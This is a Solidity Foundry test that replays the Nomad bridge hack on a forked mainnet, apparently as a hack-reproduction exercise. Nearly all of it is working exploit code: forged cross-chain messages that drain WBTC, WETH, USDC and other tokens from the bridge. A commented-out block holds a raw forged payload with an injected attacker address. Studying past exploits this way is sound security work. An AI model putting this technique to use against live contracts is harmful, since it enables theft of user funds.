// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {NomadAttacker} from "../../src/Nomad/NomadAttack.sol";

interface IReplica {
   function process(bytes memory _message) external returns (bool _success);
}

interface INomadBase {
    function localDomain() external view returns (uint32);
}


contract NomadHack is Test {

    address attacker = makeAddr("attacker");
    

    // tokens
   address[] public tokens = [
       0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599, // WBTC - 0
       0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2, // WETH - 1
       0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48, // USDC - 2
       0xdAC17F958D2ee523a2206206994597C13D831ec7, // USDT - 3
       0x6B175474E89094C44Da98b954EedeAC495271d0F, // DAI - 4
       0x3432B6A60D23Ca0dFCa7761B7ab56459D9C964D0, // FRAX - 5
       0xD417144312DbF50465b1C641d016962017Ef6240  // CQT - 6
   ];

    address nomadReplica = 0x5D94309E5a0090b165FA4181519701637B6DAEBA;

    address nomadBridge = 0x88A69B4E698A4B090DF6CF5Bd7B2D47325Ad30A3;

    address nomadRouter = 0xD3dfD3eDe74E0DCEBC1AA685e151332857efCe2d;

    uint256[] public initialBalances;

    modifier checkSolvedByPlayer() {
        vm.startPrank(attacker, attacker);
        _;
        vm.stopPrank();
        _isSolved();
    }

    function setUp() public {
        vm.createSelectFork((vm.envString("MAINNET_FORKING_URL")), 15259100); // 1 block before the attack
        for (uint i = 0; i < tokens.length; i++){
            initialBalances.push(IERC20(tokens[i]).balanceOf(nomadBridge));
        }
    }

    function test_initialState() public view {
        for(uint i = 0; i < tokens.length; i++){
            assertEq(IERC20(tokens[i]).balanceOf(nomadBridge), initialBalances[i], "Nomad should have assets");
            assertEq(IERC20(tokens[i]).balanceOf(attacker), 0, "Attacker should have no assets");
        }        

        for (uint i = 0; i < tokens.length; i++){
            assertEq(IERC20(tokens[i]).balanceOf(nomadBridge), initialBalances[i], "Initial balances should match");
        }
    }
    
    function test_Hack() public checkSolvedByPlayer{

        
        NomadAttacker exploiter = new NomadAttacker();

        // uint32 replicaLocalDomain = INomadBase(nomadReplica).localDomain();

        // console.log("Replica local domain:", replicaLocalDomain); //OHHHHH ok I get it now... this isn't the actual localDomain we pass in the payload because we're forging a cross-chain message and basically faking that it came from the router on the moonbeam chain
    
        // for(uint i = 0; i < 5; i++) {
        //     bytes32 value = vm.load(nomadBridge, bytes32(uint256(i)));
        //     console.log("Storage slot", i, ":", uint256(value));
        // }

        for (uint i = 0; i < tokens.length; i++){
            bytes memory payload = exploiter.generatePayload(attacker, tokens[i], IERC20(tokens[i]).balanceOf(nomadBridge)); // 1 WBTC
            IReplica(nomadReplica).process(payload);
            if (i == 0) {
                bytes memory fullpayload = abi.encodeWithSignature("process(bytes)", payload);
                console.log("Full Payload to match tx data:");
                console.logBytes(fullpayload);
            }
            // console.log("asset: ", tokens[i]);
        }


    }

    /**@dev just a little experiment but it screws up the _isSolved function so commenting out for now
    //IT WORKS THOUGH
    **/
    // function test_injectedAddress() public {
    //     /*@Dev Input Data:
    //     Function: process(bytes _message)

    //     //Could also just replace his address with my own and .call to copy hack 0xa8C83B1b30291A3a1a118058b5445cC83041Cd9d

    //     // Original input data
    //     MethodID: 0x928bc4b2
    //     [0]:  0000000000000000000000000000000000000000000000000000000000000020
    //     [1]:  00000000000000000000000000000000000000000000000000000000000000d1
    //     [2]:  6265616d000000000000000000000000d3dfd3ede74e0dcebc1aa685e1513328
    //     [3]:  57efce2d000013d60065746800000000000000000000000088a69b4e698a4b09
    //     [4]:  0df6cf5bd7b2d47325ad30a3006574680000000000000000000000002260fac5
    //     [5]:  e5542a773aa44fbcfedf7c193bc2c59903000000000000000000000000a8c83b //HERE is the attacker's address
    //     [6]:  1b30291a3a1a118058b5445cc83041cd9d000000000000000000000000000000
    //     [7]:  00000000000000000000000002540be400e6e85ded018819209cfb948d074cb6
    //     [8]:  5de145734b5b0852e4a5db25cac2b8c39a000000000000000000000000000000
    //     */

    //     //Manually recreated tx data:
    //     bytes memory payload = hex"928bc4b2000000000000000000000000000000000000000000000000000000000000002000000000000000000000000000000000000000000000000000000000000000d16265616d000000000000000000000000d3dfd3ede74e0dcebc1aa685e151332857efce2d000013d60065746800000000000000000000000088a69b4e698a4b090df6cf5bd7b2d47325ad30a3006574680000000000000000000000002260fac5e5542a773aa44fbcfedf7c193bc2c599030000000000000000000000009dF0C6b0066D5317aA5b38B36850548DaCCa6B4e00000000000000000000000000000000000000000000000000000002540be400e6e85ded018819209cfb948d074cb65de145734b5b0852e4a5db25cac2b8c39a000000000000000000000000000000";
    // LOOK ->>                                                                                                                                                                                                                                                                                                                                                                                                                               ^^INJECTED ATTACKER ADDRESS^^
    //     (bool success, ) = nomadReplica.call(payload);    
    //     require(success, "Inject Attack failed");
    //     console.log("Injected Test Attacker WBTC balance:", IERC20(tokens[0]).balanceOf(attacker));              
    // }  

    function _isSolved() internal view {

        for (uint i = 0; i < tokens.length; i++){
            assertEq(IERC20(tokens[i]).balanceOf(nomadBridge), 0, "Nomad should have no assets");
            assertEq(IERC20(tokens[i]).balanceOf(attacker), initialBalances[i], "Attacker should have all assets");
            console.log("Attacker Final Balance of Token ", tokens[i],": ", IERC20(tokens[i]).balanceOf(attacker));
        }
    }

}
